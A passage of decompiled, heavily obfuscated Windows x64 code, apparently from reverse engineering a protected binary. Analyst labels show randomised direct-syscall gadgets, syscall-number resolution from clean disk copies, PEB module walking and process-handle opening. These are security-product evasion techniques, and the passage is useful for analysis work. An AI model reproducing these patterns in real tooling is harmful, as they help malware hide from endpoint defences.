LABEL_455:
    v390 = 0i64;
    goto LABEL_459;
  }
  _RCX = *(unsigned int *)(v222 + v228 + 36) + v222;
  _DH = ((unsigned __int16)v395 >> 8) ^ ((unsigned __int16)(v379 | (1 << (v230 & 0xF))) >> 8);
  __asm { rcr     dh, cl }
  v389 = *(unsigned int *)(*(unsigned int *)(v222 + v228 + 28)
                         + v222
                         + 4i64 * *(unsigned __int16 *)(_RCX + 2i64 * (unsigned int)v3));
  if ( (unsigned int)v389 >= (unsigned int)v228 )
  {
    v391 = v228 + *(_DWORD *)(v509 + 4);
    if ( (unsigned int)v389 >= v391 )
      goto LABEL_458;
    *(_QWORD *)v485 = v222;
    *(_QWORD *)&v485[8] = v509;
    v485[16] = 0;
    *(_DWORD *)&v485[20] = v3;
    sub_7FF61F24E4F0(v394, v426, v485);
  }
  else
  {
    if ( !(_DWORD)v389 )
      goto LABEL_455;
LABEL_458:
    v390 = v389 + v222;
LABEL_459:
    *(_QWORD *)v426 = v390;
    LOBYTE(v427) = 1;
  }
LABEL_242:
  v444[40] = v427;
  if ( (_BYTE)v427 == 1 )
  {
    v234 = *(void **)v426;
  }
  else
  {
    v235 = *(_OWORD *)&v426[8];
    v236 = *(_OWORD *)&v426[24];
    memset(&v426[8], 0, 32);
    *(_OWORD *)&v444[8] = v235;
    *(_OWORD *)&v444[24] = v236;
    v234 = &unk_7FF61F98AF00;
  }
  *(_QWORD *)v444 = v234;
  sub_7FF61F24DB10(v426);
  if ( !v444[40] )
  {
    v237 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v237 + 8) = 1;
    *(_DWORD *)(v237 + 16) = 1273154644;
    *(_WORD *)(v237 + 20) = 22;
    *(_QWORD *)v237 = &unk_7FF61F98AA70;
    *(_QWORD *)v426 = v237;
    sub_7FF61F28A0E0(&v444[8], v426);
    if ( *(_QWORD *)v426 )
      (***(void (__fastcall ****)(_QWORD, __int64))v426)(*(_QWORD *)v426, 1i64);
    v215 = *(_QWORD *)&v444[24];
    v216 = *(_QWORD **)&v444[8];
    v217 = *(_QWORD **)&v444[16];
    memset(&v444[8], 0, 32);
    *(_QWORD *)v426 = &unk_7FF61F98AF00;
    memset(&v426[8], 0, 32);
    sub_7FF61F289F10(v426);
    sub_7FF61F24DB10(v444);
LABEL_262:
    if ( v216 )
    {
      if ( v216 != v217 )
      {
        v238 = v216;
        do
        {
          if ( *v238 )
            (**(void (__fastcall ***)(_QWORD, __int64))*v238)(*v238, 1i64);
          ++v238;
        }
        while ( v238 != v217 );
      }
      if ( (unsigned __int64)(v215 - (_QWORD)v216) >= 0x1000 )
      {
        if ( (unsigned __int64)v216 - *(v216 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v216 = (_QWORD *)*(v216 - 1);
      }
      sub_7FF61F55F4AC(v216);
    }
    v76 = 0;
    goto LABEL_273;
  }
  v77 = *(_QWORD *)v444;
  sub_7FF61F24DB10(v444);
  if ( v77 )
    qword_7FF61FA5C690 = v77 ^ 0x57B13D1AE8C91977i64;
  v76 = 0;
LABEL_274:
  v6 = *(_QWORD *)(v504 + 24);
  v509 = *(_QWORD *)(v404 + 8);
  v239 = sub_7FF61F55F470(32i64);
  __asm { rcr     rcx, 0B1h }
  LOBYTE(_RCX) = v241;
  *(_QWORD *)(v239 + 8) = 0x100000001i64;
  BYTE1(_RCX) = __ROL1__(v242, v241);
  __asm
  {
    rcr     ch, 0AFh
    rcl     ch, cl
  }
  *(_QWORD *)v239 = &unk_7FF61F98BA30;
  *(_QWORD *)(v239 + 16) = sub_7FF61F28A2E0;
  UInt32 = v509;
  *(_QWORD *)(v239 + 24) = v509;
  if ( v76 )
  {
    v3 = g_MT19937_StatePtr;
    if ( g_MT19937_StatePtr )
    {
      v244 = (unsigned __int64)(g_SyscallGadgetPool_VecEnd - g_SyscallGadgetPool_VecBegin) >> 3;
      if ( (_DWORD)v244 )
      {
        v247 = (unsigned int)v244;
        v248 = (unsigned int)v244
             * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
        if ( (int)v244 - 1 >= (unsigned int)v248 && -(int)v244 % (unsigned int)v244 > (unsigned int)v248 )
        {
          v250 = -(int)v244 % (unsigned int)v244;
          do
            v248 = v247 * (unsigned int)Exens_MT19937_NextUInt32((unsigned int *)v3);
          while ( v250 > (unsigned int)v248 );
        }
        UInt32 = HIDWORD(v248);
        __asm { rcl     r8d, 0Dh }
      }
      else
      {
        UInt32 = (unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
      }
      v252 = (int)UInt32;
      LODWORD(v252) = UInt32;
      v246 = (__int64 (__fastcall **)(__int64, unsigned int *, __int64, __int64 *, __int64, _QWORD, _QWORD))(g_SyscallGadgetPool_VecBegin + 8 * v252);
    }
    else
    {
      v246 = (__int64 (__fastcall **)(__int64, unsigned int *, __int64, __int64 *, __int64, _QWORD, _QWORD))g_SyscallGadgetPool_VecBegin;
    }
    v245 = (*v246)(UInt32, (unsigned int *)v6, -1i64, &v500, 4096i64, 0i64, 0i64);
  }
  else
  {
    LODWORD(v392) = 4096;
    v245 = ((__int64 (__fastcall *)(__int64, unsigned __int64, __int64, __int64 *, void **, _DWORD, _DWORD))v77)(
             UInt32,
             v6,
             -1i64,
             &v500,
             v392,
             0,
             0);
  }
  v253 = v245;
  if ( !_InterlockedDecrement((volatile signed __int32 *)(v239 + 8)) )
  {
    LOWORD(v76) = v239 + 12;
    (**(void (__fastcall ***)(__int64))v239)(v239);
    if ( !_InterlockedDecrement((volatile signed __int32 *)(v239 + 12)) )
      (*(void (__fastcall **)(__int64))(*(_QWORD *)v239 + 8i64))(v239);
  }
  if ( v253 < 0 )
  {
    v262 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v262 + 8) = 18;
    *(_DWORD *)(v262 + 16) = -1762063649;
    *(_WORD *)(v262 + 20) = 232;
    *(_QWORD *)v262 = &loc_7FF61F98AAB8;
    *(_DWORD *)(v262 + 24) = v253;
    v485[8] = -123;
    *(_QWORD *)v485 = &unk_7FF61F993860;
    v485[16] = 2;
    *(_QWORD *)&v485[24] = v262;
    sub_7FF61F3E6B90(v426, v485);
    v263 = *(_OWORD *)&v426[8];
    v264 = *(_OWORD *)&v426[24];
    memset(&v426[8], 0, 32);
    *(_OWORD *)&v444[8] = v263;
    *(_OWORD *)&v444[24] = v264;
    *(_QWORD *)v444 = &unk_7FF61F993858;
    _CX = 12278;
    __asm { rcl     cx, cl }
    v444[40] = 0;
    *(_QWORD *)v426 = &unk_7FF61F98AA68;
    if ( *(_QWORD *)&v485[24] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v485[24])(*(_QWORD *)&v485[24], 1i64);
    goto LABEL_305;
  }
  v509 = v500;
  v254 = sub_7FF61F55F470(32i64);
  *(_QWORD *)(v254 + 8) = 0x100000001i64;
  *(_QWORD *)v254 = &unk_7FF61F98BA30;
  _DX = (unsigned __int16)v395;
  *(_QWORD *)(v254 + 16) = sub_7FF61F28A2E0;
  __asm { rcl     dx, 0Ch }
  v256 = v509;
  *(_QWORD *)(v254 + 24) = v509;
  v257 = v504;
  v258 = *(_BYTE *)(v504 + 104);
  *(_QWORD *)(v504 + 80) = v256;
  if ( v258 != 1 )
  {
    *(_QWORD *)(v257 + 88) = v254;
    *(_DWORD *)(v257 + 96) = 4096;
    *(_BYTE *)(v257 + 104) = 1;
LABEL_302:
    *(_OWORD *)v444 = 0i64;
    goto LABEL_303;
  }
  v259 = *(volatile signed __int32 **)(v257 + 88);
  *(_QWORD *)(v257 + 88) = v254;
  if ( !v259 )
  {
    *(_DWORD *)(v257 + 96) = 4096;
    goto LABEL_302;
  }
  if ( !_InterlockedDecrement(v259 + 2) )
  {
    (**(void (__fastcall ***)(volatile signed __int32 *))v259)(v259);
    if ( !_InterlockedDecrement(v259 + 3) )
      (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v259 + 8i64))(v259);
  }
  v254 = *(_QWORD *)(v504 + 88);
  *(_DWORD *)(v504 + 96) = 4096;
  *(_OWORD *)v444 = 0i64;
  if ( !v254 )
  {
    v260 = 0i64;
    v261 = v504;
    goto LABEL_304;
  }
LABEL_303:
  _InterlockedIncrement((volatile signed __int32 *)(v254 + 8));
  v261 = v504;
  v260 = *(_QWORD *)(v504 + 88);
  LODWORD(v259) = (__int16)v76;
  LOWORD(v259) = ~(_WORD)v76;
LABEL_304:
  v267 = *(_QWORD *)(v261 + 80);
  v268 = __CFSHL__((_WORD)v259, 2);
  LOBYTE(v259) = __ROL2__((_WORD)v259, 2);
  BYTE1(v259) = (unsigned __int8)!v268 >> v267;
  *(_QWORD *)v444 = v267;
  _EBX = (unsigned int)v259 | 0x6E1A548A;
  v270 = _EBX;
  LOBYTE(_EBX) = _EBX + BYTE1(_EBX);
  BYTE1(_EBX) = v270;
  *(_QWORD *)&v444[8] = v260;
  v444[40] = 1;
  LOWORD(_EBX) = _EBX ^ 8;
  __asm { rcl     ebx, 36h }
LABEL_305:
  v2 = (volatile signed __int32 *)*((_QWORD *)&v404 + 1);
  if ( *((_QWORD *)&v404 + 1) )
  {
    if ( !_InterlockedDecrement((volatile signed __int32 *)(*((_QWORD *)&v404 + 1) + 8i64)) )
    {
      (**(void (__fastcall ***)(volatile signed __int32 *))v2)(v2);
      if ( !_InterlockedDecrement(v2 + 3) )
        (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v2 + 8i64))(v2);
    }
  }
LABEL_309:
  BYTE8(v443[2]) = v444[40];
  if ( (v444[40] & 1) != 0 )
  {
    v39 = *(void **)v444;
    v26 = *(_QWORD *)&v444[8];
    goto LABEL_311;
  }
  v271 = *(_OWORD *)&v444[16];
  v272 = *(_QWORD *)&v444[32];
  v26 = *(_QWORD *)&v444[8];
  memset(&v444[8], 0, 32);
  v443[1] = v271;
  *(_QWORD *)&v443[2] = v272;
  v39 = &unk_7FF61F993858;
LABEL_313:
  *(_QWORD *)&v443[0] = v39;
  *((_QWORD *)&v443[0] + 1) = v26;
  sub_7FF61F380A00(v444);
  if ( !BYTE8(v443[2]) )
  {
    v291 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v291 + 8) = 1;
    *(_DWORD *)(v291 + 16) = -1762063649;
    *(_WORD *)(v291 + 20) = 263;
    *(_QWORD *)v291 = &unk_7FF61F98AA70;
    *(_QWORD *)v444 = v291;
    if ( *(_QWORD *)&v443[1] == *((_QWORD *)&v443[1] + 1) )
    {
      sub_7FF61F225570((char *)v443 + 8, *(_QWORD *)&v443[1], v444);
    }
    else
    {
      *(_QWORD *)v444 = 0i64;
      **(_QWORD **)&v443[1] = v291;
      *(_QWORD *)&v443[1] += 8i64;
    }
    if ( *(_QWORD *)v444 )
      (***(void (__fastcall ****)(_QWORD, __int64))v444)(*(_QWORD *)v444, 1i64);
    v273 = *((_QWORD *)&v443[1] + 1);
    v6 = *(_QWORD *)&v443[2];
    *(_OWORD *)((char *)&v443[1] + 8) = 0i64;
    v3 = *((_QWORD *)&v443[0] + 1);
    v274 = *(_QWORD *)&v443[1];
    *(_OWORD *)((char *)v443 + 8) = 0i64;
    sub_7FF61F380A00(v443);
    v444[40] = 0;
    v8 = 0;
    goto LABEL_357;
  }
  v393 = (volatile signed __int32 *)*((_QWORD *)&v443[0] + 1);
  v273 = *(_QWORD *)&v443[0];
  v443[0] = 0i64;
  sub_7FF61F380A00(v443);
  v506 = 0;
  memset(v443, 0, sizeof(v443));
  v274 = BYTE4(g_SSN_NtQueryInformationProcess_ACTIVE);
  if ( BYTE4(g_SSN_NtQueryInformationProcess_ACTIVE) == 1 )
  {
    v275 = g_SSN_NtQueryInformationProcess_ACTIVE;
    v276 = 356440083 * *(_DWORD *)off_7FF61FA4CE78(0x719FA9CFE77CC3FCi64, 0x77F10D0A58ADF1FBi64, v444);
    LODWORD(v2) = -1706698710 - v276;
    v277 = (-1706698710 - v276) % 0xAu;
    v278 = v277 - 7;
    if ( v277 < 7 )
      v278 = v277 + 3;
    v279 = (*((__int64 (__fastcall **)(_QWORD, _QWORD, _BYTE *))&unk_7FF61FA4CAD8 + v278 + 101))(
             v275 ^ (unsigned int)(-1965096744 - v276),
             (unsigned int)v2,
             v444);
    v280 = 1511689537 * *(_DWORD *)off_7FF61FA4CE88(0x98D1431B4E9FCECBui64, 0x6FD10D1ACC978357i64, v444);
    _CL = v276 - 113;
    __rdtsc();
    _RDX = 138547333i64 * (unsigned int)(v276 - 516788849);
    _AX = ((v276 + 28047) ^ 0xF8B8) - v273;
    __asm { rcr     ax, cl }
    LODWORD(_RDX) = 32 * ((v276 - 516788849) / 0x1Fu);
    __asm { rcr     edx, cl }
    _CX = v276 + 28047 - 31 * ((v276 - 516788849) / 0x1Fu) + 1;
    __asm { rcl     cx, cl }
    v6 = (unsigned int)(v279 - (_DWORD)v2);
    v287 = (v280 << (v276
                   - 113
                   - 31 * ((HIDWORD(_RDX) + ((unsigned int)(v276 - 516788849 - HIDWORD(_RDX)) >> 1)) >> 4)
                   + 1)) | (v280 >> ~(v276
                                    - 113
                                    - 31
                                    * ((HIDWORD(_RDX) + ((unsigned int)(v276 - 516788849 - HIDWORD(_RDX)) >> 1)) >> 4)));
    _R8 = v6;
    __asm { rcl     r8w, 0B0h }
    v289 = v287 % 0xA - 7;
    if ( v287 % 0xA < 7 )
      v289 = v287 % 0xA + 3;
    v3 = (*((unsigned int (__fastcall **)(_QWORD, _QWORD, _BYTE *))&unk_7FF61FA4CAD8 + v289 + 101))(
           (unsigned int)v6,
           v287,
           v444) ^ v287;
    v290 = v3 + v276 - 2113058256;
    if ( !v290 )
    {
LABEL_320:
      if ( !qword_7FF61FA5BB30 )
      {
        v316 = NtCurrentPeb()->Ldr;
        Flink = v316->InMemoryOrderModuleList.Flink;
        sub_7FF61F871010(v459, &Flink[-1], 152i64);
        sub_7FF61F871010(&v465, &v316->InLoadOrderModuleList, 152i64);
        *(_QWORD *)&v444[8] = Flink;
        sub_7FF61F871010(&v444[16], v459, 152i64);
        v446 = 1;
        v447 = (__int64)&v316->InMemoryOrderModuleList;
        sub_7FF61F871010(v448, &v465, 152i64);
        v449 = 1;
        v450[0] = 0;
        sub_7FF61F26F723(0i64, v450, 0i64);
      }
      v318 = ((__int64 (__fastcall *)(__int64, _QWORD, _OWORD *, __int64, int *))(qword_7FF61FA5BB30 ^ 0x57B13D1AE8C91977i64))(
               v273,
               0i64,
               v443,
               48i64,
               &v506);
      goto LABEL_347;
    }
  }
  else
  {
    v290 = Exens_ResolveSSN_FromCleanDiskOrKnownDlls(793603210, -1393533267);
    if ( !v290 )
      goto LABEL_320;
  }
  if ( (v274 & 1) == 0 )
  {
    v292 = 356440083 * *(_DWORD *)off_7FF61FA4CE78(0x719FA9CFE77CC3FCi64, 0x77F10D0A58ADF1FBi64, v444);
    v293 = 1511689537 * *(_DWORD *)off_7FF61FA4CE88(0x98D1431B4E9FCECBui64, 0x6FD10D1ACC978357i64, v444);
    _BX = (__int16)v2 >> 15;
    __asm { rcl     bl, 0ADh }
    v295 = v292 - 31 * ((v292 - 516788849) / 0x1Fu) - 113;
    v296 = (v293 << (v295 + 1)) | (v293 >> ~v295);
    v297 = (unsigned int)v296 % 0xA + 102;
    v3 = 101i64;
    if ( (unsigned int)v296 % 0xA == 9 )
      v297 = 101i64;
    v298 = qword_7FF61FA4C638[v297]((unsigned int)v296 ^ (v290 - v292 + 2113058256), v296, v444);
    __asm { rcl     r8w, 0BEh }
    v300 = (unsigned int)(-1706698710 - v292);
    v301 = v300 + v298;
    _R9D = (__int16)v273;
    LOBYTE(_R9D) = _R8;
    _CL = 10 * ((unsigned int)v300 / 0xA);
    __asm { rcr     r9d, cl }
    v305 = (unsigned int)v300 % 0xA + 102;
    if ( (unsigned int)v300 % 0xA == 9 )
      v305 = 101i64;
    g_SSN_NtQueryInformationProcess_ACTIVE = (-1965096744 - v292) ^ (unsigned int)qword_7FF61FA4C638[v305](
                                                                                    v301,
                                                                                    v300,
                                                                                    v444) | 0x100000000i64;
  }
  v6 = g_MT19937_StatePtr;
  if ( g_MT19937_StatePtr )
  {
    v306 = (unsigned __int64)(g_SyscallGadgetPool_VecEnd - g_SyscallGadgetPool_VecBegin) >> 3;
    v3 = (unsigned int)(v306 - 1);
    if ( (_DWORD)v306 )
    {
      v310 = (unsigned int)v306
           * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
      if ( (unsigned int)v3 >= (unsigned int)v310 )
      {
        v311 = -(int)v306 % (unsigned int)v306;
        if ( v311 > (unsigned int)v310 )
        {
          v3 = v311;
          do
            v310 = (unsigned int)v306 * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)v6);
          while ( (unsigned int)v3 > (unsigned int)v310 );
        }
      }
      _RCX = HIDWORD(v310);
    }
    else
    {
      _RCX = (unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
    }
    v312 = 8i64 * (int)_RCX;
    v313 = __CFADD__(g_SyscallGadgetPool_VecBegin, v312);
    v309 = (__int64 (__fastcall **)(int *, _QWORD, _OWORD *, __int64, int *))(g_SyscallGadgetPool_VecBegin + v312);
    __asm { rcl     r8b, cl }
    LOWORD(_RCX) = _RCX + v313 + (_WORD)_RCX;
    __asm { rcr     rcx, 2Dh }
  }
  else
  {
    v309 = (__int64 (__fastcall **)(int *, _QWORD, _OWORD *, __int64, int *))g_SyscallGadgetPool_VecBegin;
  }
  v318 = (*v309)(&v506, 0i64, v443, 48i64, &v506);
LABEL_347:
  v319 = v318;
  if ( v318 < 0 )
  {
    v321 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v321 + 8) = 18;
    *(_DWORD *)(v321 + 16) = -1762063649;
    *(_WORD *)(v321 + 20) = 271;
    *(_QWORD *)v321 = &loc_7FF61F98AAB8;
    *(_DWORD *)(v321 + 24) = v319;
    v426[8] = -123;
    *(_QWORD *)v426 = &unk_7FF61F993860;
    v426[16] = 5;
    *(_QWORD *)&v426[24] = v321;
    v322 = sub_7FF61F3E6B90(v444, v426);
    v273 = *(_QWORD *)&v444[24];
    *((_QWORD *)&v323 + 1) = v274;
    *(_QWORD *)&v323 = v322;
    v6 = *(_QWORD *)&v444[32];
    _R13 = (v323 >> 6) - 95;
    __asm { rcl     r13b, 24h }
    v3 = *(_QWORD *)&v444[8];
    v274 = *(_QWORD *)&v444[16];
    memset(&v444[8], 0, 32);
    *(_QWORD *)v444 = &unk_7FF61F98AA68;
    if ( *(_QWORD *)&v426[24] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v426[24])(*(_QWORD *)&v426[24], 1i64);
    v7 = &unk_7FF61F993858;
    v8 = 0;
  }
  else
  {
    v320 = LODWORD(v443[2]);
    *(_QWORD *)(v504 + 112) = LODWORD(v443[2]) | 0x100000000i64;
    v7 = (void *)(v320 | (unsigned __int64)&unk_7FF61F993858 & 0xFFFFFFFF00000000ui64);
    v8 = 1;
  }
  BYTE1(v2) = BYTE1(v393);
  if ( v393 )
  {
    if ( !_InterlockedDecrement(v393 + 2) )
    {
      (**(void (__fastcall ***)(volatile signed __int32 *))v393)(v393);
      if ( !_InterlockedDecrement(v393 + 3) )
        (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v393 + 8i64))(v393);
    }
  }
  v444[40] = v8;
  if ( v8 )
    goto LABEL_3;
LABEL_357:
  *(_QWORD *)&v444[8] = v3;
  *(_QWORD *)&v444[16] = v274;
  *(_QWORD *)&v444[24] = v273;
  v7 = &unk_7FF61F993858;
  *(_QWORD *)v444 = &unk_7FF61F993858;
  *(_QWORD *)&v444[32] = v6;
LABEL_358:
  v325 = v8;
  if ( !v8 )
  {
    v326 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v326 + 8) = 1;
    *(_DWORD *)(v326 + 16) = -1762063649;
    *(_WORD *)(v326 + 20) = 280;
    *(_QWORD *)v326 = &unk_7FF61F98AA70;
    *(_QWORD *)v426 = v326;
    if ( *(_QWORD *)&v444[16] == *(_QWORD *)&v444[24] )
    {
      sub_7FF61F225570(&v444[8], *(_QWORD *)&v444[16], v426);
    }
    else
    {
      *(_QWORD *)v426 = 0i64;
      **(_QWORD **)&v444[16] = v326;
      *(_QWORD *)&v444[16] += 8i64;
    }
    if ( *(_QWORD *)v426 )
      (***(void (__fastcall ****)(_QWORD, __int64))v426)(*(_QWORD *)v426, 1i64);
    v327 = *(_OWORD *)&v444[8];
    v328 = *(_OWORD *)&v444[24];
    memset(&v444[8], 0, 32);
    v411 = v327;
    v412 = v328;
    v410 = &unk_7FF61F993858;
    v413 = 0;
    v325 = v444[40];
  }
  if ( (v325 & 1) == 0 )
  {
    *(_QWORD *)v444 = &unk_7FF61F98AA68;
    v2 = *(volatile signed __int32 **)&v444[8];
    if ( *(_QWORD *)&v444[8] )
    {
      v329 = *(volatile signed __int32 **)&v444[16];
      if ( *(_QWORD *)&v444[8] != *(_QWORD *)&v444[16] )
      {
        do
        {
          if ( *(_QWORD *)v2 )
            (***(void (__fastcall ****)(_QWORD, __int64))v2)(*(_QWORD *)v2, 1i64);
          v2 += 2;
        }
        while ( v2 != v329 );
        v2 = *(volatile signed __int32 **)&v444[8];
      }
      if ( *(_QWORD *)&v444[24] - (_QWORD)v2 >= 0x1000ui64 )
      {
        if ( (unsigned __int64)v2 - *((_QWORD *)v2 - 1) - 8 < 0x20 )
        {
          v2 = (volatile signed __int32 *)*((_QWORD *)v2 - 1);
          goto LABEL_376;
        }
LABEL_461:
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      }
LABEL_376:
      sub_7FF61F55F4AC(v2);
    }
  }
  if ( v8 )
  {
    v330 = &unk_7FF61F993870;
    LODWORD(v330) = (unsigned int)&unk_7FF61F993870;
    *(_QWORD *)&v414 = v330;
    Exens_Proc_NtOpenProcess((char)&v414, v426, (unsigned int)v7, 0x410u);
    v485[32] = v426[32];
    if ( v426[32] == 1 )
    {
      v331 = *(void **)v426;
      v332 = *(_QWORD *)&v426[8];
      *(_OWORD *)v426 = 0i64;
    }
    else
    {
      v334 = *(_OWORD *)&v426[16];
      v332 = *(_QWORD *)&v426[8];
      memset(&v426[8], 0, 24);
      *(_OWORD *)&v485[16] = v334;
      v331 = &unk_7FF61F98AA68;
    }
    *(_QWORD *)v485 = v331;
    *(_QWORD *)&v485[8] = v332;
    sub_7FF61F3E5FD0(v426);
    if ( v485[32] )
    {
      v335 = *(_QWORD *)v485;
      v336 = *(volatile signed __int32 **)&v485[8];
      v465 = *(_OWORD *)v485;
      *(_OWORD *)v485 = 0i64;
      sub_7FF61F3E5FD0(v485);
      if ( !byte_7FF61FA5B8E8 )
        sub_7FF62033C42F(&word_7FF61FA5B8F0);
      if ( word_7FF61FA5B8F0 )
      {
        (*(void (__fastcall **)(__int64, char *, __int64, _BYTE *, __int64, _QWORD))(*(_QWORD *)v335 + 56i64))(
          v335,
          v485,
          26i64,
          v459,
          8i64,
          0i64);
        v426[32] = v485[32];
        if ( v485[32] )
        {
          v337 = *(_QWORD *)v459 != 0i64;
          if ( !v336 )
            goto LABEL_388;
LABEL_394:
          _InterlockedIncrement(v336 + 2);
          v336 = (volatile signed __int32 *)*((_QWORD *)&v465 + 1);
          v335 = v465;
          goto LABEL_395;
        }
        *(_QWORD *)v426 = &unk_7FF61F98AA68;
        v368 = *(__int64 **)&v485[24];
        v369 = *(__int64 **)&v485[16];
        *(_OWORD *)&v426[8] = *(_OWORD *)&v485[8];
        *(_QWORD *)&v426[24] = *(_QWORD *)&v485[24];
        v370 = sub_7FF61F55F470(24i64);
        *(_BYTE *)(v370 + 8) = 1;
        *(_DWORD *)(v370 + 16) = -418917238;
        *(_WORD *)(v370 + 20) = 74;
        *(_QWORD *)v370 = &unk_7FF61F98AA70;
        *(_QWORD *)v485 = v370;
        if ( v369 == v368 )
        {
          sub_7FF61F225570(&v426[8], v369, v485);
        }
        else
        {
          *(_QWORD *)v485 = 0i64;
          *v369 = v370;
          *(_QWORD *)&v426[16] += 8i64;
        }
        if ( *(_QWORD *)v485 )
          (***(void (__fastcall ****)(_QWORD, __int64))v485)(*(_QWORD *)v485, 1i64);
        LOBYTE(v394[2]) = 0;
        *(_QWORD *)&v394[0] = &unk_7FF61F98AA68;
        *(_OWORD *)((char *)v394 + 8) = *(_OWORD *)&v426[8];
        *((_QWORD *)&v394[1] + 1) = *(_QWORD *)&v426[24];
        LODWORD(v443[0]) = 81;
        LODWORD(v480) = -1514273378;
        *(_QWORD *)&v419 = 0i64;
        *(_QWORD *)v426 = &v419;
        v426[8] = 3;
        *(_QWORD *)&v426[16] = &v480;
        *(_QWORD *)&v426[24] = v443;
        sub_7FF61F225AF0(v426);
        if ( !(_QWORD)v419 )
        {
          sub_7FF61F2259B0(v426, "NOT FOUND");
          sub_7FF61F7EAA78(v426, &_TI2_AVlogic_error_std__);
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        }
        v459[8] = -127;
        *(_QWORD *)v459 = &unk_7FF61F98A598;
        v459[16] = 3;
        *(_QWORD *)&v459[24] = v419;
        sub_7FF61F225100(v485, v394, v459);
        v371 = *(_OWORD *)&v485[8];
        _BitScanReverse(&_CX, v6);
        ++HIBYTE(_CX);
        v373 = *(_OWORD *)&v485[24];
        __asm { rcl     ch, 2Bh }
        HIBYTE(_CX) ^= v374;
        __asm { rcl     ch, 8Dh }
        memset(&v485[8], 0, 32);
        *(_OWORD *)&v426[8] = v371;
        *(_OWORD *)&v426[24] = v373;
        *(_QWORD *)v426 = &unk_7FF61F98A590;
        LOBYTE(v427) = 0;
        *(_QWORD *)v485 = &unk_7FF61F98AA68;
        *(_QWORD *)v459 = &unk_7FF61F98A598;
        if ( *(_QWORD *)&v459[24] )
          (***(void (__fastcall ****)(_QWORD, __int64))&v459[24])(*(_QWORD *)&v459[24], 1i64);
        if ( (v394[2] & 1) == 0 )
        {
          *(_QWORD *)&v394[0] = &unk_7FF61F98AA68;
          v375 = (_QWORD *)*((_QWORD *)&v394[0] + 1);
          if ( *((_QWORD *)&v394[0] + 1) )
          {
            v376 = *(_QWORD **)&v394[1];
            if ( *((_QWORD *)&v394[0] + 1) != *(_QWORD *)&v394[1] )
            {
              do
              {
                if ( *v375 )
                  (**(void (__fastcall ***)(_QWORD, __int64))*v375)(*v375, 1i64);
                ++v375;
              }
              while ( v375 != v376 );
              v375 = (_QWORD *)*((_QWORD *)&v394[0] + 1);
            }
            if ( *((_QWORD *)&v394[1] + 1) - (_QWORD)v375 >= 0x1000ui64 )
            {
              if ( (unsigned __int64)v375 - *(v375 - 1) - 8 >= 0x20 )
                sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
              v375 = (_QWORD *)*(v375 - 1);
            }
            sub_7FF61F55F4AC(v375);
            v336 = (volatile signed __int32 *)*((_QWORD *)&v465 + 1);
          }
        }
      }
      else
      {
        v337 = 0;
        if ( v336 )
          goto LABEL_394;
LABEL_388:
        v336 = 0i64;
LABEL_395:
        *(_DWORD *)v426 = 1040;
        v426[4] = v337;
        *(_QWORD *)&v426[8] = v335;
        *(_QWORD *)&v426[16] = v336;
        LOBYTE(v427) = 1;
      }
      if ( v336 )
      {
        if ( !_InterlockedDecrement(v336 + 2) )
        {
          (**(void (__fastcall ***)(volatile signed __int32 *))v336)(v336);
          if ( !_InterlockedDecrement(v336 + 3) )
            (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v336 + 8i64))(v336);
        }
      }
    }
    else
    {
      LODWORD(v419) = 75;
      LODWORD(v443[0]) = -1514273378;
      *(_QWORD *)&v465 = 0i64;
      *(_QWORD *)v426 = &v465;
      v426[8] = 3;
      *(_QWORD *)&v426[16] = v443;
      *(_QWORD *)&v426[24] = &v419;
      sub_7FF61F225AF0(v426);
      if ( !(_QWORD)v465 )
      {
        sub_7FF61F2259B0(v426, "NOT FOUND");
        sub_7FF61F7EAA78(v426, &_TI2_AVlogic_error_std__);
        goto LABEL_461;
      }
      v459[8] = -127;
      *(_QWORD *)v459 = &unk_7FF61F98A598;
      v459[16] = 3;
      *(_QWORD *)&v459[24] = v465;
      sub_7FF61F225100(v394, v485, v459);
      v338 = *(_OWORD *)((char *)v394 + 8);
      v339 = *(_OWORD *)((char *)&v394[1] + 8);
      memset((char *)v394 + 8, 0, 32);
      *(_OWORD *)&v426[8] = v338;
      *(_OWORD *)&v426[24] = v339;
      _CH = BYTE1(v2);
      *(_QWORD *)v426 = &unk_7FF61F98A590;
      LOBYTE(v427) = 0;
      __asm { rcl     ch, 24h }
      *(_QWORD *)&v394[0] = &unk_7FF61F98AA68;
      *(_QWORD *)v459 = &unk_7FF61F98A598;
      if ( *(_QWORD *)&v459[24] )
        (***(void (__fastcall ****)(_QWORD, __int64))&v459[24])(*(_QWORD *)&v459[24], 1i64);
      sub_7FF61F3E5FD0(v485);
    }
    v444[40] = v427;
    if ( (_BYTE)v427 == 1 )
    {
      v444[4] = v426[4];
      *(_DWORD *)v444 = *(_DWORD *)v426;
      v342 = *(_QWORD *)&v426[16];
      v341 = *(_QWORD *)&v426[8];
      *(_OWORD *)&v426[8] = 0i64;
    }
    else
    {
      v343 = *(_OWORD *)&v426[24];
      v341 = *(_QWORD *)&v426[8];
      v342 = *(_QWORD *)&v426[16];
      memset(&v426[8], 0, 32);
      *(_OWORD *)&v444[24] = v343;
      *(_QWORD *)v444 = &unk_7FF61F98A590;
    }
    *(_QWORD *)&v444[8] = v341;
    *(_QWORD *)&v444[16] = v342;
    sub_7FF61F216BD0(v426);
    if ( v444[40] )
    {
      v426[4] = v444[4];
